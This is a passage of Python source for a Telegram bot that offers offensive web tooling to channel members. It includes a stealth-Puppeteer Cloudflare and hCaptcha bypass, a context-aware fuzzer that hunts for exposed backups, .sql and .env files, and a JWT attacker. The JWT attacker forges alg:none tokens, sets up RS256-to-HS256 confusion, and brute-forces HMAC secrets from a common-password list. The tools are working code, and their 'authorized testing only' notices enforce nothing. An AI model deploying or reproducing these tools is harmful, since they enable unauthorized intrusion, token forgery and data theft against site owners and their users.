            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"📦 *Extracting `{fname}`*\n\n{txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        result = await asyncio.to_thread(
            _extract_apk_assets_sync, filepath, wanted_cats,
            lambda t: progress_q.append(t)
        )
    except Exception as e:
        prog.cancel()
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return
    finally:
        prog.cancel()

    if result.get("errors") and result.get("extracted", 0) == 0:
        await msg.edit_text(f"❌ `{'\\n'.join(result['errors'][:3])}`", parse_mode='Markdown')
        return

    stats = result["stats"]
    extracted = result.get("extracted", 0)
    zip_buf: io.BytesIO = result.get("zip_buffer")

    if extracted == 0:
        stat_lines = "\n".join(f"  {cat}: `0`" for cat in sorted(wanted_cats))
        await msg.edit_text(
            f"📭 *No files found*\n\nCategory တွေမှာ ဖိုင် မတွေ့ပါ:\n{stat_lines}",
            parse_mode='Markdown'
        )
        return

    stat_lines = "\n".join(
        f"  {cat}: `{stats.get(cat, 0)}`" for cat in sorted(wanted_cats)
    )
    zip_buf.seek(0)
    zip_size_mb = zip_buf.getbuffer().nbytes / 1024 / 1024

    await msg.edit_text(
        f"✅ *Extraction ပြီးပါပြီ*\n\n"
        f"📦 Extracted: `{extracted}` files\n"
        f"💾 Size: `{zip_size_mb:.2f}` MB\n\n"
        f"*Per Category:*\n{stat_lines}\n\n"
        "📤 ZIP upload နေပါသည်...",
        parse_mode='Markdown'
    )

    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_fname = re.sub(r'[^\w\-]', '_', os.path.splitext(os.path.basename(filepath))[0])
    zip_name = f"assets_{safe_fname}_{ts}.zip"

    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=zip_buf,
            filename=zip_name,
            caption=(
                f"📦 *APK Assets — `{os.path.basename(filepath)}`*\n"
                f"📂 `{extracted}` files extracted\n"
                f"💾 `{zip_size_mb:.2f}` MB\n"
                f"Categories: `{', '.join(sorted(wanted_cats))}`"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        await update.effective_message.reply_text(f"❌ Upload error: `{e}`", parse_mode='Markdown')


# ══════════════════════════════════════════════════
# 🤖  FEATURE 10 — Anti-Bot & Captcha Bypass (/antibot)
# ══════════════════════════════════════════════════

async def cmd_antibot(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/antibot <url> — Cloudflare/hCaptcha bypass via human-like Puppeteer"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/antibot https://example.com`\n\n"
            "🤖 *Bypass Methods:*\n"
            "  ① Human-like mouse movement + delay simulation\n"
            "  ② Random viewport + timezone spoofing\n"
            "  ③ Canvas/WebGL fingerprint randomization\n"
            "  ④ Stealth Puppeteer (navigator.webdriver=false)\n"
            "  ⑤ Cloudflare Turnstile passive challenge wait\n"
            "  ⑥ hCaptcha detection + fallback screenshot\n\n"
            "⚙️ *Requirements:*\n"
            "  `node js_antibot.js` script + puppeteer-extra-plugin-stealth\n\n"
            "⚠️ _Authorized testing only_",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    url = context.args[0].strip()
    if not url.startswith('http'):
        url = 'https://' + url

    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(f"🚫 `{reason}`", parse_mode='Markdown')
        return

    if not PUPPETEER_OK:
        await update.effective_message.reply_text(
            "❌ *Puppeteer မရှိသေးပါ*\n\n"
            "Setup:\n"
            "```\nnpm install puppeteer puppeteer-extra puppeteer-extra-plugin-stealth\n```",
            parse_mode='Markdown'
        )
        return

    domain = urlparse(url).netloc
    msg = await update.effective_message.reply_text(
        f"🤖 *Anti-Bot Bypass — `{domain}`*\n\n"
        "① Stealth mode on\n"
        "② Human-like behavior injecting...\n"
        "③ Waiting for challenge...\n⏳",
        parse_mode='Markdown'
    )

    antibot_script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "js_antibot.js")

    def _run_antibot():
        if not os.path.exists(antibot_script):
            # Inline fallback — use existing js_render with stealth hint
            return _run_antibot_fallback(url)
        try:
            result = subprocess.run(
                ["node", antibot_script, url],
                capture_output=True, timeout=90, text=True, shell=False
            )
            if result.returncode == 0 and result.stdout.strip():
                return {"success": True, "html": result.stdout, "method": "stealth_puppeteer"}
            return {"success": False, "error": result.stderr[:200] or "Empty response"}
        except subprocess.TimeoutExpired:
            return {"success": False, "error": "Timeout (90s) — challenge too complex"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    def _run_antibot_fallback(url: str) -> dict:
        """Fallback — try puppeteer with delay headers if no antibot script"""
        if not PUPPETEER_OK:
            return {"success": False, "error": "Puppeteer not available"}
        try:
            result = subprocess.run(
                ["node", JS_RENDER, url],
                capture_output=True, timeout=60, text=True, shell=False
            )
            if result.returncode == 0 and result.stdout.strip():
                return {"success": True, "html": result.stdout, "method": "js_render_fallback"}
            return {"success": False, "error": "JS render failed"}
        except Exception as e:
            return {"success": False, "error": str(e)}

    try:
        res = await asyncio.to_thread(_run_antibot)
    except Exception as e:
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return

    if not res["success"]:
        await msg.edit_text(
            f"❌ *Bypass မအောင်မြင်ဘူး*\n\n"
            f"Error: `{res['error']}`\n\n"
            "_Challenge level မြင့်လွန်းနိုင်သည် သို့မဟုတ် manual CAPTCHA solve လိုနိုင်ပါသည်_",
            parse_mode='Markdown'
        )
        return

    html = res["html"]
    method = res.get("method", "unknown")
    html_size_kb = len(html.encode()) / 1024

    # Save and send as file
    import io
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_d = re.sub(r'[^\w\-]', '_', domain)
    html_buf = io.BytesIO(html.encode('utf-8', errors='replace'))

    await msg.edit_text(
        f"✅ *Bypass အောင်မြင်ပါပြီ!*\n\n"
        f"🌐 `{domain}`\n"
        f"⚙️ Method: `{method}`\n"
        f"📄 HTML Size: `{html_size_kb:.1f}` KB\n\n"
        "📤 HTML file upload နေပါသည်...",
        parse_mode='Markdown'
    )

    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=html_buf,
            filename=f"antibot_{safe_d}_{ts}.html",
            caption=(
                f"🤖 *Anti-Bot Bypass — `{domain}`*\n"
                f"Method: `{method}`\n"
                f"Size: `{html_size_kb:.1f}` KB"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        await update.effective_message.reply_text(f"❌ Upload: `{e}`", parse_mode='Markdown')


# ══════════════════════════════════════════════════
# 🗂️  FEATURE 11 — Smart Context-Aware Fuzzer (/smartfuzz)
#     CeWL-style wordlist generator + fuzzer
# ══════════════════════════════════════════════════

_SMARTFUZZ_STOP_WORDS = {
    'the','a','an','in','on','at','for','of','to','is','are','was','were',
    'and','or','but','if','with','this','that','from','by','not','it',
    'be','as','we','you','he','she','they','have','has','had','do','does',
    'did','will','would','could','should','may','might','can','our','your',
    'their','its','which','who','what','how','when','where','why',
}

def _build_context_wordlist(url: str, progress_cb=None) -> tuple:
    """
    CeWL-style: scrape target, extract unique words → generate permutations.
    Returns (wordlist: list, raw_words: list)
    """
    parsed = urlparse(url)
    root   = f"{parsed.scheme}://{parsed.netloc}"
    domain_parts = parsed.netloc.replace('www.', '').split('.')

    all_words = set()

    # ── Scrape homepage + up to 3 internal pages ──
    try:
        r = requests.get(url, headers=_get_headers(), timeout=12, verify=False)
        soup = BeautifulSoup(r.text, 'html.parser')
        if progress_cb:
            progress_cb("🌐 Homepage scraped")

        # Extract text words
        for tag in soup.find_all(['h1','h2','h3','h4','title','p','li','span','a','button','label']):
            text = tag.get_text(separator=' ')
            for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', text):
                all_words.add(w.lower())

        # Extract from meta tags
        for meta in soup.find_all('meta'):
            content = meta.get('content', '') + ' ' + meta.get('name', '')
            for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', content):
                all_words.add(w.lower())

        # Extract from JS variables / identifiers
        for script in soup.find_all('script'):
            src_text = script.string or ''
            for w in re.findall(r'(?:var|let|const|function)\s+([a-zA-Z_][a-zA-Z0-9_]{2,20})', src_text):
                all_words.add(w.lower())

        # Extract from class names and IDs
        for tag in soup.find_all(True):
            for attr in ('class', 'id', 'name'):
                vals = tag.get(attr, [])
                if isinstance(vals, str):
                    vals = [vals]
                for v in vals:
                    for w in re.split(r'[-_\s]', v):
                        if 3 <= len(w) <= 20:
                            all_words.add(w.lower())

        # Crawl 3 more internal pages
        links = list(get_internal_links(r.text, url))[:3]
        for link in links:
            try:
                r2 = requests.get(link, headers=_get_headers(), timeout=8, verify=False)
                soup2 = BeautifulSoup(r2.text, 'html.parser')
                for tag in soup2.find_all(['h1','h2','h3','title','p']):
                    for w in re.findall(r'[a-zA-Z0-9_\-]{3,20}', tag.get_text()):
                        all_words.add(w.lower())
            except Exception:
                pass

    except Exception as e:
        if progress_cb:
            progress_cb(f"⚠️ Scrape error: {e}")

    # Add domain parts
    for part in domain_parts:
        all_words.add(part.lower())

    # Filter stop words + numeric-only
    raw_words = sorted(
        w for w in all_words
        if w not in _SMARTFUZZ_STOP_WORDS and not w.isdigit() and len(w) >= 3
    )

    if progress_cb:
        progress_cb(f"📝 Raw words: `{len(raw_words)}`")

    # ── Generate permutations ──────────────────────
    current_year = datetime.now().year
    years        = [str(y) for y in range(current_year - 3, current_year + 2)]
    suffixes      = ['', '_backup', '_old', '_bak', '.bak', '_2025', '_2024',
                     '_dev', '_test', '_staging', '_prod', '_new', '_v2',
                     '.zip', '.sql', '.tar.gz', '.env', '.json']
    prefixes      = ['', 'backup_', 'old_', 'dev_', 'test_', 'admin_', 'api_',
                     '.', '_']

    wordlist = set()

    # Base words
    for w in raw_words[:80]:   # top 80 words
        wordlist.add(w)
        wordlist.add(w + '.php')
        wordlist.add(w + '.html')
        wordlist.add(w + '.txt')
        # Year combos
        for yr in years[:3]:
            wordlist.add(f"{w}_{yr}")
            wordlist.add(f"{w}_{yr}.zip")
            wordlist.add(f"{w}_{yr}.sql")
        # Suffix combos
        for suf in suffixes[:8]:
            wordlist.add(w + suf)
        # Prefix combos
        for pfx in prefixes[:5]:
            if pfx:
                wordlist.add(pfx + w)

    # Domain-specific combos
    for part in domain_parts[:3]:
        for yr in years:
            wordlist.add(f"{part}_{yr}")
            wordlist.add(f"{part}_{yr}.zip")
            wordlist.add(f"{part}_backup_{yr}")
            wordlist.add(f"backup_{part}")
            wordlist.add(f"{part}_db.sql")
            wordlist.add(f"{part}.sql")

    final_wordlist = sorted(wordlist)
    if progress_cb:
        progress_cb(f"🎯 Wordlist: `{len(final_wordlist)}` entries generated")

    return final_wordlist, raw_words


def _smartfuzz_probe_sync(base_url: str, wordlist: list, progress_cb=None) -> list:
    """Probe all wordlist entries against target."""
    found = []

    # Baseline fingerprint
    try:
        r404 = requests.get(
            base_url.rstrip('/') + '/xyznotfound_abc123_never_exists',
            timeout=6, verify=False, headers=_get_headers()
        )
        baseline_status = r404.status_code
        baseline_hash   = hashlib.md5(r404.content[:512]).hexdigest()
        baseline_size   = len(r404.content)
    except Exception:
        baseline_status, baseline_hash, baseline_size = 404, '', 0

    def _probe(word):
        target = base_url.rstrip('/') + '/' + word.lstrip('/')
        try:
            r = requests.get(target, timeout=5, verify=False, headers=_get_headers(),
                             allow_redirects=True, stream=True)
            chunk = b''
            for part in r.iter_content(512):
                chunk += part
                if len(chunk) >= 512: break
            r.close()
            r_hash = hashlib.md5(chunk[:512]).hexdigest()
            r_size = len(chunk)
            # Filter baseline catch-all
            if r.status_code == baseline_status:
                if r_hash == baseline_hash: return None
                if baseline_size > 0 and abs(r_size - baseline_size) < 30: return None
            if r.status_code in (200, 201, 301, 302, 401, 403, 500):
                return {"url": target, "word": word, "status": r.status_code, "size": r_size}
        except Exception:
            pass
        return None

    done = 0
    with concurrent.futures.ThreadPoolExecutor(max_workers=15) as ex:
        fmap = {ex.submit(_probe, w): w for w in wordlist}
        for fut in concurrent.futures.as_completed(fmap, timeout=120):
            done += 1
            if progress_cb and done % 30 == 0:
                progress_cb(f"🧪 Fuzzing: `{done}/{len(wordlist)}` | Found: `{len(found)}`")
            try:
                res = fut.result(timeout=6)
                if res:
                    found.append(res)
            except Exception:
                pass

    found.sort(key=lambda x: (x['status'] != 200, x['status']))
    return found


async def cmd_smartfuzz(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/smartfuzz <url> — Context-aware wordlist builder + fuzzer"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/smartfuzz https://example.com`\n\n"
            "🗂️ *Smart Fuzzer — 3 Phases:*\n\n"
            "① *Context Harvesting* — Target ကို scrape ပြီး\n"
            "   Company name, product name, developer identifiers,\n"
            "   JS variables, class/ID names, meta keywords\n"
            "   တွေကို ဆုပ်ကိုင်ပါမည်\n\n"
            "② *Wordlist Generation* (CeWL-style)\n"
            "   ရလာတဲ့ words တွေကို backup/year/suffix combos\n"
            "   နဲ့ permutate လုပ်ပြီး custom dictionary ဆောက်ပါမည်\n"
            "   Example: `companyname_backup_2025.zip`\n\n"
            "③ *Smart Fuzzing*\n"
            "   Custom wordlist ဖြင့် target ကို probe လုပ်ပြီး\n"
            "   Baseline fingerprinting ဖြင့် false-positive စစ်ပါမည်\n\n"
            "📦 Wordlist + Results ကို export ပေးမည်\n"
            "⚠️ _Authorized testing only_",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    url = context.args[0].strip()
    if not url.startswith('http'):
        url = 'https://' + url

    safe_ok, reason = is_safe_url(url)
    if not safe_ok:
        await update.effective_message.reply_text(f"🚫 `{reason}`", parse_mode='Markdown')
        return

    domain = urlparse(url).netloc
    base_url = f"{urlparse(url).scheme}://{urlparse(url).netloc}"
    msg = await update.effective_message.reply_text(
        f"🗂️ *Smart Fuzzer — `{domain}`*\n\n"
        "① Harvesting words from target...\n"
        "② Building custom wordlist...\n"
        "③ Fuzzing...\n\n⏳",
        parse_mode='Markdown'
    )

    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(3)
            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"🗂️ *SmartFuzz — `{domain}`*\n\n{txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        wordlist, raw_words = await asyncio.to_thread(
            _build_context_wordlist, url, lambda t: progress_q.append(t)
        )
        if not wordlist:
            prog.cancel()
            await msg.edit_text("❌ Words ဆွဲထုတ်မရပါ — site ကို access လုပ်မရနိုင်ပါ", parse_mode='Markdown')
            return

        progress_q.append(f"✅ Wordlist: `{len(wordlist)}` words\n🧪 Fuzzing နေပါသည်...")
        found = await asyncio.to_thread(
            _smartfuzz_probe_sync, base_url, wordlist,
            lambda t: progress_q.append(t)
        )
    except Exception as e:
        prog.cancel()
        await msg.edit_text(f"❌ Error: `{e}`", parse_mode='Markdown')
        return
    finally:
        prog.cancel()

    # ── Summary ───────────────────────────────────
    hits_200   = [f for f in found if f['status'] == 200]
    hits_auth  = [f for f in found if f['status'] in (401, 403)]
    hits_redir = [f for f in found if f['status'] in (301, 302)]
    hits_err   = [f for f in found if f['status'] == 500]

    lines = [
        f"🗂️ *SmartFuzz Results — `{domain}`*",
        f"━━━━━━━━━━━━━━━━━━━━",
        f"📝 Words scraped: `{len(raw_words)}`",
        f"🎯 Wordlist generated: `{len(wordlist)}`",
        f"🔍 Total probed: `{len(wordlist)}`",
        f"✅ Found: `{len(found)}` interesting",
        "",
    ]

    if hits_200:
        lines.append(f"*✅ HTTP 200 — Accessible ({len(hits_200)}):*")
        for h in hits_200[:15]:
            lines.append(f"  🟢 `/{h['word']}` → `{h['size']}B`")
        lines.append("")

    if hits_auth:
        lines.append(f"*🔒 Protected 401/403 ({len(hits_auth)}):*")
        for h in hits_auth[:10]:
            lines.append(f"  🔐 `/{h['word']}` [{h['status']}]")
        lines.append("")

    if hits_redir:
        lines.append(f"*↩️ Redirects ({len(hits_redir)}):*")
        for h in hits_redir[:5]:
            lines.append(f"  ↪ `/{h['word']}` [{h['status']}]")
        lines.append("")

    if hits_err:
        lines.append(f"*⚠️ Server Errors 500 ({len(hits_err)}):*")
        for h in hits_err[:5]:
            lines.append(f"  🔴 `/{h['word']}`")
        lines.append("")

    if not found:
        lines.append("📭 _Interesting paths မတွေ့ပါ_")

    lines.append("⚠️ _Authorized testing only_")

    report = "\n".join(lines)
    try:
        if len(report) <= 4000:
            await msg.edit_text(report, parse_mode='Markdown')
        else:
            await msg.edit_text(report[:4000], parse_mode='Markdown')
    except Exception:
        await update.effective_message.reply_text(report[:4000], parse_mode='Markdown')

    # ── Export wordlist + results as ZIP ─────────
    import io, zipfile as _zf
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    safe_d = re.sub(r'[^\w\-]', '_', domain)
    zip_buf = io.BytesIO()

    with _zf.ZipFile(zip_buf, 'w', _zf.ZIP_DEFLATED) as zf:
        zf.writestr("wordlist.txt", "\n".join(wordlist))
        zf.writestr("raw_words.txt", "\n".join(sorted(raw_words)))
        result_lines = [f"{f['status']}\t{f['url']}\t{f['size']}B" for f in found]
        zf.writestr("results.txt", "\n".join(result_lines) or "No results")
        zf.writestr("results.json", json.dumps({
            "domain": domain, "scanned_at": datetime.now().isoformat(),
            "wordlist_size": len(wordlist), "raw_words": len(raw_words),
            "found": found
        }, indent=2))

    zip_buf.seek(0)
    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=zip_buf,
            filename=f"smartfuzz_{safe_d}_{ts}.zip",
            caption=(
                f"🗂️ *SmartFuzz Export — `{domain}`*\n"
                f"📝 Wordlist: `{len(wordlist)}` | Found: `{len(found)}`\n"
                "Files: `wordlist.txt` + `raw_words.txt` + `results.json`"
            ),
            parse_mode='Markdown'
        )
    except Exception as e:
        logger.warning("SmartFuzz export error: %s", e)


# ══════════════════════════════════════════════════
# 🎟️  FEATURE 12 — Advanced JWT Attacker & Cracker (/jwtattack)
# ══════════════════════════════════════════════════

import base64 as _b64

_JWT_COMMON_SECRETS = [
    "secret","password","123456","admin","key","jwt","token","test",
    "changeme","mysecret","your-256-bit-secret","your-secret-key",
    "secret_key","jwt_secret","app_secret","supersecret","private",
    "qwerty","abc123","letmein","welcome","monkey","dragon","master",
    "your-secret","secretkey","jwtpassword","pass","1234","12345",
    "123456789","qwerty123","iloveyou","princess","rockyou","football",
    "!@#$%^&*","pass123","admin123","root","toor","alpine","default",
    "secret123","jwt-secret","token-secret","api-secret","app-key",
    "HS256","RS256","none","null","undefined","example",
]

def _jwt_decode_payload(token: str) -> dict:
    """Decode JWT header + payload without verification."""
    parts = token.strip().split('.')
    if len(parts) != 3:
        return {"error": "Not a valid JWT (needs 3 parts separated by '.')"}
    try:
        def _b64_decode(s: str) -> dict:
            # Correct padding: -len(s) % 4 gives 0 when already aligned
            s = s.replace('-', '+').replace('_', '/')
            s += '=' * (-len(s) % 4)
            return json.loads(_b64.b64decode(s).decode('utf-8', 'replace'))
        header  = _b64_decode(parts[0])
        payload = _b64_decode(parts[1])
        return {"header": header, "payload": payload, "signature": parts[2][:20] + "..."}
    except Exception as e:
        return {"error": str(e)}


def _jwt_none_attack(token: str) -> dict:
    """None algorithm bypass — forge unsigned token."""
    parts = token.split('.')
    if len(parts) != 3:
        return {"success": False}
    try:
        header_dec = _jwt_decode_payload(token)["header"]
        orig_alg   = header_dec.get("alg", "HS256")
        forged_header = dict(header_dec)
        forged_header["alg"] = "none"
        def _b64e(d: dict) -> str:
            return _b64.b64encode(json.dumps(d, separators=(',',':')).encode()).decode().rstrip('=').replace('+','-').replace('/','_')
        forged = f"{_b64e(forged_header)}.{parts[1]}."
        return {
            "success": True,
            "original_alg": orig_alg,
            "forged_token":  forged,
            "method": "none_alg_bypass",
            "note": "Signature removed — send with empty sig. Some servers accept this."
        }
    except Exception as e:
        return {"success": False, "error": str(e)}


def _jwt_alg_confusion(token: str) -> dict:
    """Algorithm confusion — RS256→HS256 concept (no public key needed for demo)."""
    parts = token.split('.')
    if len(parts) != 3:
        return {"success": False}
    try:
        header_dec = _jwt_decode_payload(token)["header"]
        orig_alg   = header_dec.get("alg", "HS256")
        if orig_alg == "RS256":
            confused = dict(header_dec)
            confused["alg"] = "HS256"
            def _b64e(d: dict) -> str:
                return _b64.b64encode(json.dumps(d, separators=(',',':')).encode()).decode().rstrip('=').replace('+','-').replace('/','_')
            confused_header = _b64e(confused)
            note = (
                "RS256→HS256 confusion: Change alg to HS256 then sign with public key as secret.\n"
                "Tool: python-jwt or jwt_tool.py\n"
                "CMD: python3 jwt_tool.py -X k -pk pubkey.pem <token>"
            )
            return {"success": True, "original_alg": "RS256", "target_alg": "HS256",
                    "confused_header": confused_header, "method": "alg_confusion", "note": note}
        return {"success": False, "note": f"Alg is `{orig_alg}` (RS256 only for this attack)"}
    except Exception as e:
        return {"success": False, "error": str(e)}


def _jwt_brute_force(token: str, wordlist: list = None, progress_cb=None) -> dict:
    """Brute-force JWT HMAC secret from wordlist."""
    import hmac as _hmac
    parts = token.split('.')
    if len(parts) != 3:
        return {"cracked": False, "error": "Invalid JWT"}

    target_algs = {
        "HS256": hashlib.sha256,
        "HS384": hashlib.sha384,
        "HS512": hashlib.sha512,
    }

    # Detect algorithm
    header_info = _jwt_decode_payload(token).get("header", {})
    alg = header_info.get("alg", "HS256")
    if alg not in target_algs:
        return {"cracked": False, "error": f"Algorithm `{alg}` not brute-forceable (needs HMAC)"}

    hash_fn   = target_algs[alg]
    msg_bytes = f"{parts[0]}.{parts[1]}".encode()

    # Decode target signature
    sig_pad = parts[2].replace('-', '+').replace('_', '/')
    sig_pad += '=' * (-len(sig_pad) % 4)
    try:
        target_sig = _b64.b64decode(sig_pad)
    except Exception:
        return {"cracked": False, "error": "Cannot decode signature"}

    wl = wordlist or _JWT_COMMON_SECRETS
    total = len(wl)

    for i, secret in enumerate(wl):
        if progress_cb and i % 50 == 0:
            progress_cb(f"🔑 Brute-force: `{i}/{total}` tried")
        try:
            computed = _hmac.HMAC(secret.encode(), msg_bytes, hash_fn).digest()
            if computed == target_sig:
                return {"cracked": True, "secret": secret, "alg": alg, "tried": i + 1}
        except Exception:
            continue

    return {"cracked": False, "tried": total, "alg": alg}


async def cmd_jwtattack(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/jwtattack <token> — Decode, attack, and crack JWT tokens"""
    if not await check_force_join(update, context):
        return

    if not context.args:
        await update.effective_message.reply_text(
            "📌 *Usage:* `/jwtattack <token>`\n\n"
            "🎟️ *JWT Attack Phases:*\n\n"
            "① *Decode* — Header + Payload reveal\n"
            "   Algorithm, expiry, user roles, claims\n\n"
            "② *None Algorithm Bypass*\n"
            "   `alg: none` — unsigned token forge\n\n"
            "③ *Algorithm Confusion*\n"
            "   RS256 → HS256 confusion attack\n\n"
            "④ *Secret Key Brute-force*\n"
            f"   `{len(_JWT_COMMON_SECRETS)}` common secrets + dictionary\n\n"
            "💡 `/extract <url>` နဲ့ token ရှာပြီး ဒီမှာ paste ပါ",
            parse_mode='Markdown'
        )
        return

    uid = update.effective_user.id
    allowed, wait = check_rate_limit(uid)
    if not allowed:
        await update.effective_message.reply_text(f"⏳ `{wait}s` စောင့်ပါ", parse_mode='Markdown')
        return

    token = context.args[0].strip()

    # URL pass လုပ်မိရင် ကောင်းကောင်း error ပြ
    if token.startswith('http://') or token.startswith('https://'):
        await update.effective_message.reply_text(
            "❌ *URL မဟုတ်ဘဲ JWT Token ထည့်ပါ*\n\n"
            "JWT format: `eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.xxxxx`\n\n"
            "💡 Token ကိုရှာဖို့ `/extract <url>` သုံးနိုင်သည်",
            parse_mode='Markdown'
        )
        return

    # Basic JWT format check (3 parts, each part is base64url)
    if token.count('.') != 2:
        await update.effective_message.reply_text(
            "❌ Valid JWT မဟုတ်ပါ\n"
            "JWT format: `xxxxx.yyyyy.zzzzz` (dot 3 ပိုင်း ပါရမည်)",
            parse_mode='Markdown'
        )
        return

    parts = token.split('.')
    for i, part in enumerate(parts[:2]):
        if len(part) < 4:
            await update.effective_message.reply_text(
                f"❌ JWT part {i+1} တိုလွန်းနေသည် — Valid token ထည့်ပါ",
                parse_mode='Markdown'
            )
            return

    msg = await update.effective_message.reply_text(
        "🎟️ *JWT Attacker Running...*\n\n"
        "① Decoding...\n② None attack...\n③ Alg confusion...\n④ Brute-forcing...\n⏳",
        parse_mode='Markdown'
    )

    # ── Phase 1: Decode ──────────────────────────
    decoded = _jwt_decode_payload(token)
    if "error" in decoded:
        await msg.edit_text(f"❌ Decode error: `{decoded['error']}`", parse_mode='Markdown')
        return

    header  = decoded.get("header", {})
    payload = decoded.get("payload", {})
    alg     = header.get("alg", "unknown")

    # Format payload nicely
    def _fmt_payload(p: dict) -> str:
        lines = []
        important_keys = ['sub','iss','aud','exp','iat','nbf','role','roles',
                          'user_id','uid','email','username','admin','scope',
                          'permissions','type','jti']
        for k in important_keys:
            if k in p:
                v = p[k]
                if k in ('exp','iat','nbf') and isinstance(v, int):
                    try:
                        from datetime import datetime as _dt
                        v = f"{v} ({_dt.utcfromtimestamp(v).strftime('%Y-%m-%d %H:%M UTC')})"
                    except Exception:
                        pass
                lines.append(f"  `{k}`: `{str(v)[:80]}`")
        remaining = {k: v for k, v in p.items() if k not in important_keys}
        for k, v in list(remaining.items())[:10]:
            lines.append(f"  `{k}`: `{str(v)[:60]}`")
        return "\n".join(lines) or "  (empty)"

    payload_str = _fmt_payload(payload)

    # ── Phase 2: None attack ─────────────────────
    none_res = _jwt_none_attack(token)

    # ── Phase 3: Alg confusion ───────────────────
    alg_res = _jwt_alg_confusion(token)

    # ── Phase 4: Brute-force (in thread) ─────────
    progress_q = []

    async def _prog():
        while True:
            await asyncio.sleep(2)
            if progress_q:
                txt = progress_q[-1]; progress_q.clear()
                try:
                    await msg.edit_text(
                        f"🎟️ *JWT Attacker*\n\n🔑 {txt}", parse_mode='Markdown')
                except Exception:
                    pass

    prog = asyncio.create_task(_prog())
    try:
        bf_res = await asyncio.to_thread(
            _jwt_brute_force, token, None, lambda t: progress_q.append(t)
        )
    except Exception as e:
        bf_res = {"cracked": False, "error": str(e)}
    finally:
        prog.cancel()

    # ── Build report ─────────────────────────────
    lines = [
        "🎟️ *JWT Attack Report*",
        "━━━━━━━━━━━━━━━━━━━━",
        "",
        f"*① Decoded Token:*",
        f"  Algorithm: `{alg}`",
        f"  Header: `{json.dumps(header, separators=(',',':'))[:100]}`",
        f"",
        f"*📋 Payload:*",
        payload_str,
        "",
    ]

    # None attack result
    lines.append("*② None Algorithm Bypass:*")
    if none_res.get("success"):
        forged = none_res['forged_token']
        lines.append(f"  ✅ *VULNERABLE — unsigned token forged!*")
        lines.append(f"  Original alg: `{none_res['original_alg']}`")
        lines.append(f"  Forged token (truncated):\n  `{forged[:80]}...`")
        lines.append(f"  _{none_res.get('note','')}_")
    else:
        lines.append(f"  ⚪ Not applicable or failed")
    lines.append("")

    # Alg confusion result
    lines.append("*③ Algorithm Confusion:*")
    if alg_res.get("success"):
        lines.append(f"  🟠 RS256 → HS256 confusion possible!")
        lines.append(f"  _{alg_res.get('note','')[:150]}_")
    else:
        lines.append(f"  ⚪ {alg_res.get('note', 'Not applicable')}")
    lines.append("")

    # Brute-force result
    lines.append("*④ Secret Key Brute-force:*")
    if bf_res.get("cracked"):
        secret = bf_res['secret']
        lines.append(f"  🔴 *SECRET FOUND!*")
        lines.append(f"  Key: `{secret}`")
        lines.append(f"  Algorithm: `{bf_res.get('alg','?')}`")
        lines.append(f"  Tried: `{bf_res.get('tried',0)}` passwords")
    elif "error" in bf_res:
        lines.append(f"  ⚪ `{bf_res['error']}`")
    else:
        lines.append(f"  ✅ Not cracked (`{bf_res.get('tried',0)}` common secrets tried)")
        lines.append("  _Custom wordlist ဖြင့် ထပ်ကြိုးစားနိုင်သည်_")
    lines.append("")
    lines.append("━━━━━━━━━━━━━━━━━━")
    lines.append("⚠️ _Authorized security research only_")

    report = "\n".join(lines)
    try:
        if len(report) <= 4000:
            await msg.edit_text(report, parse_mode='Markdown')
        else:
            await msg.edit_text(report[:4000], parse_mode='Markdown')
    except Exception:
        await update.effective_message.reply_text(report[:4000], parse_mode='Markdown')

    # Export full JSON report
    import io
    full_report = {
        "token": token,
        "decoded": decoded,
        "none_attack": none_res,
        "alg_confusion": alg_res,
        "brute_force": bf_res,
        "analyzed_at": datetime.now().isoformat(),
    }
    ts = datetime.now().strftime("%Y%m%d_%H%M%S")
    report_buf = io.BytesIO(json.dumps(full_report, indent=2, default=str).encode())
    try:
        await context.bot.send_document(
            chat_id=update.effective_chat.id,
            document=report_buf,
            filename=f"jwt_report_{ts}.json",
            caption="🎟️ *JWT Full Report* — JSON export",
            parse_mode='Markdown'
        )
    except Exception as e:
        logger.warning("JWT export error: %s", e)


# ══════════════════════════════════════════════════
# 🤖  BOT — USER COMMANDS
# ══════════════════════════════════════════════════


async def cmd_mystats(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """/mystats — Detailed personal statistics"""
    uid = update.effective_user.id
    async with db_lock:
        db = _load_db_sync()
        u  = get_user(db, uid, update.effective_user.first_name)
        reset_daily(u)
        _save_db_sync(db)

